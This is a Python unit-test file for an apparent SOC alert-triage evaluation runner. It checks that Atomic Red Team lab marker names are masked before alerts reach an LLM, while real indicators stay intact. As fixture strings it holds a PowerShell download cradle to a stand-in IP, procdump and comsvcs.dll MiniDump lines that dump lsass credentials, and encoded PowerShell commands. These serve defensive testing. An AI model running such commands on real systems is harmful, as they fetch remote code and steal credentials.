"""Week 8: lab/test strings are hidden from the model in the evaluation runner only.

Splunk and the provider are offline fakes; the alerts are written for this test.
"""

import base64
import json
import re
from pathlib import Path
import sys
import unittest
from unittest.mock import patch

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "ai-service"))
sys.path.insert(0, str(ROOT / "evaluation"))
sys.path.insert(0, str(ROOT / "tests"))
try:
    import llm_client
    import marker_redactor
    import redaction
    import run_triage_eval as runner
    import scan_markers
    from schemas import Evidence, TriageInput, TriageOutput
    from splunk_context import ContextRow, EnrichmentResult
    import test_week8_eval_runner as fixtures
finally:
    del sys.path[:3]

CONFIG = marker_redactor.MarkerConfig()
MARKED = [
    "Atomic Red Team", "art-marker.txt", "marker", "C:\\AtomicRedTeam\\atomics\\T1003.001\\bin",
    "Invoke-AtomicTest", "Invoke-AtomicRunner.ps1", "invoke-atomicredteam-master",
    "https://github.com/redcanaryco/atomic-red-team/raw", "$env:TEMP\\t1003.001-13-dump",
    "lsass-xordump.t1003.001.dmp", "venv_t1003_001", "LabBenignCleanup", "LabT1053Marker",
    "LabT1547Marker", "LabT1053Check_235758", "Write-LabLog", "SOC_LAB_DOWNLOAD_CRADLE_V1",
    "simulated_procdump", "sample_payload.ps1", "W5-E2E-PS-POSITIVE-WIN10-CLIENT-20261122T195234Z-b9de9b43-01",
    "C:\\x\\attacks\\run.ps1", "C:\\x\\benign\\run.ps1", "T1547.001 marker", "T1059.001 obfuscated marker",
    "HKCU:\\Software\\Classes\\X').ART", "Atomic Function: x", "Author: Red Canary",
]
LEFTOVER = re.compile(
    r"atomic|marker|LabBenign|LabT1|LabLog|SOC_LAB|simulated|sample_payload|W5-E2E|redcanary|Red Canary|"
    r"t1003|\\\\attacks\\\\|\\\\benign\\\\|\)\.ART", re.IGNORECASE)
# What a verdict may rest on, including real indicators and ordinary names near the patterns.
KEPT = [
    "powershell.exe -EncodedCommand VABlAHMAdAA=", "[Convert]::FromBase64String($b)", "0x1410",
    "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7:8080/test')",
    "https://github.com/", "Test-Path C:\\Windows\\Temp\\lsass.dmp", "__PSScriptPolicyTest_ab.ps1",
    "LabVIEW.exe", "Collaboration", "T1105", "procdump.exe -ma lsass.exe", "SmartAssembly",
    "C:\\Windows\\System32\\comsvcs.dll, MiniDump", "System.Threading.AtomicInteger",
]
ENCODED = "powershell.exe -EncodedCommand VwByAGkAdABlAC0ASABvAHMAdAAgAGgAaQA="
# The user message for the first fixture alert, as sent without any marker masking.
UNMASKED_MESSAGE = (
    '{"rule_id": "PS-001", "supported_rule": true, "missing_context": [], "context": {"_time": "1800000000", '
    '"host": "HOST-1", "User": "USER-1", "Image": "powershell.exe", "CommandLine": '
    '"' + ENCODED + ' -File C:\\\\Users\\\\USER-1\\\\marker.ps1", '
    '"ParentImage": null, "ParentCommandLine": null, "EventCode": "1", "activity_type": null, "TaskName": null, '
    '"TargetImage": null, "GrantedAccess": null, "signal": null, "src_ip": null, "failed_events": null, '
    '"bucket_start": null}, "enrichment": {"status": "disabled"}}')


def build(command: str, row_value: str) -> tuple[TriageInput, EnrichmentResult]:
    alert = TriageInput.from_webhook({"result": {
        "rule_id": "CD-001", "event_key": "v1:" + "c" * 64, "EventCode": "1", "host": "WKS-HANOI-07",
        "CommandLine": command, "GrantedAccess": "0x1410", "failed_events": "12",
        "TargetImage": "C:\\Windows\\System32\\lsass.exe"}})
    row = ContextRow(id="ctx-1", time="1800000000.1", event_code="1", relation="child_process",
                     fields={"CommandLine": row_value, "GrantedAccess": "0x1410"})
    return alert, EnrichmentResult(status="ok", rows=[row])


def masked(command: str, row_value: str = "cmd.exe"):
    return marker_redactor.mask(redaction.redact(*build(command, row_value)), CONFIG)


class MaskingTests(unittest.TestCase):
    def test_no_pattern_is_left_in_payload_or_rows(self):
        for text in MARKED:
            with self.subTest(text=text):
                result = masked(f"run {text} now", f"child {text}")
                sent = llm_client.build_messages(result.alert, result.enrichment)[1]["content"]
                self.assertNotRegex(sent, LEFTOVER)

    def test_fields_the_verdict_rests_on_are_untouched(self):
        for text in KEPT:
            with self.subTest(text=text):
                self.assertEqual(marker_redactor.MarkerMasker(CONFIG).text(text), text)
        result = masked("rundll32 comsvcs.dll marker")
        for key, value in (("GrantedAccess", "0x1410"), ("failed_events", "12"), ("EventCode", "1")):
            self.assertEqual(result.alert.context[key], value)
        self.assertEqual(result.alert.context["TargetImage"], "C:\\Windows\\System32\\lsass.exe")
        self.assertEqual(result.alert.missing_context(), ())

    def test_same_string_gets_the_same_token_and_evidence_still_matches(self):
        original = build("schtasks /tn LabT1053Marker", "schtasks /tn labt1053marker /run")
        result = marker_redactor.mask(redaction.redact(*original), CONFIG)
        command = result.alert.context["CommandLine"]
        row = result.enrichment.rows[0].fields["CommandLine"]
        self.assertEqual((command, row), ("schtasks /tn OBJ-1", "schtasks /tn OBJ-1 /run"))
        report = TriageOutput(
            event_key="v1:x", severity="medium", verdict="true_positive", source="llm",
            summary="Task OBJ-1 on HOST-1", next_steps=["Check OBJ-1"],
            evidence=[Evidence(field="CommandLine", value=command),
                      Evidence(field="CommandLine", value=row, source="enrichment", ref="ctx-1")])
        for item in report.evidence:
            self.assertTrue(llm_client.evidence_matches(item, result.alert, result.enrichment))
        restored = result.restore(report, *original)
        self.assertEqual(restored.summary, "Task LabT1053Marker on WKS-HANOI-07")
        self.assertEqual(restored.evidence[1].value, "schtasks /tn labt1053marker /run")

    def test_attack_and_benign_names_get_the_same_kind_of_token(self):
        self.assertEqual(masked("tn LabT1053Marker").alert.context["CommandLine"],
                         masked("tn LabBenignCleanup").alert.context["CommandLine"])

    def test_masking_twice_changes_nothing_and_tokens_do_not_collide(self):
        once = masked(" ; ".join(MARKED), "marker")
        twice = marker_redactor.mask(once, CONFIG)
        self.assertEqual((twice.alert, twice.enrichment), (once.alert, once.enrichment))
        for token in ("OBJ-1", "OBJ-23"):
            self.assertIsNone(redaction.TOKEN_RE.search(token))
            self.assertIsNone(re.fullmatch(r"ctx-[0-9]+", token))
            self.assertIsNone(CONFIG.pattern.search(token))
        for token in ("HOST-1", "USER-2", "IP-3", "ctx-1"):
            self.assertIsNone(marker_redactor.TOKEN_RE.search(token))

    def test_token_already_in_the_log_is_not_reused(self):
        self.assertEqual(masked("echo OBJ-4 marker").alert.context["CommandLine"], "echo OBJ-4 OBJ-5")

    def test_name_cut_at_the_field_limit_is_masked(self):
        self.assertEqual(masked("dir C:\\AtomicRe").alert.context["CommandLine"], "dir C:\\OBJ-1")

    def test_lab_string_is_masked_after_the_domain_inside_it_became_a_token(self):
        alert, enrichment = build("x SOC_LAB_DOWNLOAD_CRADLE_V1", "cmd.exe")
        identity = redaction.redact(alert, enrichment, {"domains": ["LAB"]})
        self.assertIn("SOC_DOMAIN-1_", identity.alert.context["CommandLine"])
        result = marker_redactor.mask(identity, CONFIG)
        self.assertEqual(result.alert.context["CommandLine"], "x OBJ-1")
        self.assertEqual(result.redactor.restore_text("OBJ-1"), "SOC_LAB_DOWNLOAD_CRADLE_V1")

    def test_encoded_content_is_not_rewritten(self):
        blob = base64.b64encode("Write-Host 'marker'".encode("utf-16-le")).decode()
        command = f"powershell.exe -EncodedCommand {blob}"
        self.assertEqual(masked(command).alert.context["CommandLine"], command)


class RunnerFlagTests(fixtures.RunnerRealProviderTests):
    def setUp(self):
        marked = {**fixtures.PAYLOADS[0], "CommandLine": f"{ENCODED} -File C:\\Users\\{fixtures.USER}\\marker.ps1"}
        self.enterContext(patch.object(fixtures, "PAYLOADS", [marked, fixtures.PAYLOADS[1]]))
        super().setUp()

    def first_alert_message(self) -> str:
        return next(m for m in (body["messages"][1]["content"] for body in self.sent) if '"PS-001"' in m)

    def config(self, name):
        return json.loads((self.tmp / "evaluation" / "results" / name / "config.json").read_text(encoding="utf-8"))

    def test_off_is_byte_identical_to_the_unmasked_message(self):
        self.run_main("--name", "off", "--branches", "B-", "--mask-markers", "off")
        self.assertEqual(self.first_alert_message().encode(), UNMASKED_MESSAGE.encode())
        self.assertEqual({r["mask_markers"] for r in self.calls("off")}, {"off"})
        self.assertEqual(self.config("off")["mask_markers"], "off")

    def test_default_is_on_and_recorded_in_every_result_file(self):
        self.run_main("--name", "on", "--branches", "B-,B")
        self.assertEqual(len(self.sent), 4)
        self.assertNotIn("marker", json.dumps(self.sent))
        self.assertEqual(self.first_alert_message(), UNMASKED_MESSAGE.replace("marker.ps1", "OBJ-1.ps1"))
        self.assertEqual({r["mask_markers"] for r in self.calls("on")}, {"on"})
        config = self.config("on")
        self.assertEqual((config["mask_markers"], config["marker_patterns"]["sha256"]), ("on", CONFIG.sha256))
        self.assertIn("evaluation/marker_patterns.json", config["files_sha256"])
        reports = self.tmp / ".local" / "eval" / "results" / "on" / "reports.jsonl"
        self.assertEqual({json.loads(line)["mask_markers"]
                          for line in reports.read_text(encoding="utf-8").splitlines()}, {"on"})
        self.assertEqual(scan_markers.scan(reports, {}, CONFIG.suspect_words), {})

    def test_safety_split_refuses_masking(self):
        with self.assertRaises(SystemExit) as raised:
            runner.main(["--split", "safety", "--name", "s", "--mask-markers", "on"])
        self.assertIn("safety", str(raised.exception))
        self.assertEqual(self.sent, [])


# Only the flag tests run here; the inherited runner tests belong to their own module.
for _name in [n for n in dir(fixtures.RunnerRealProviderTests) if n.startswith("test_")]:
    setattr(RunnerFlagTests, _name, None)


if __name__ == "__main__":
    unittest.main()
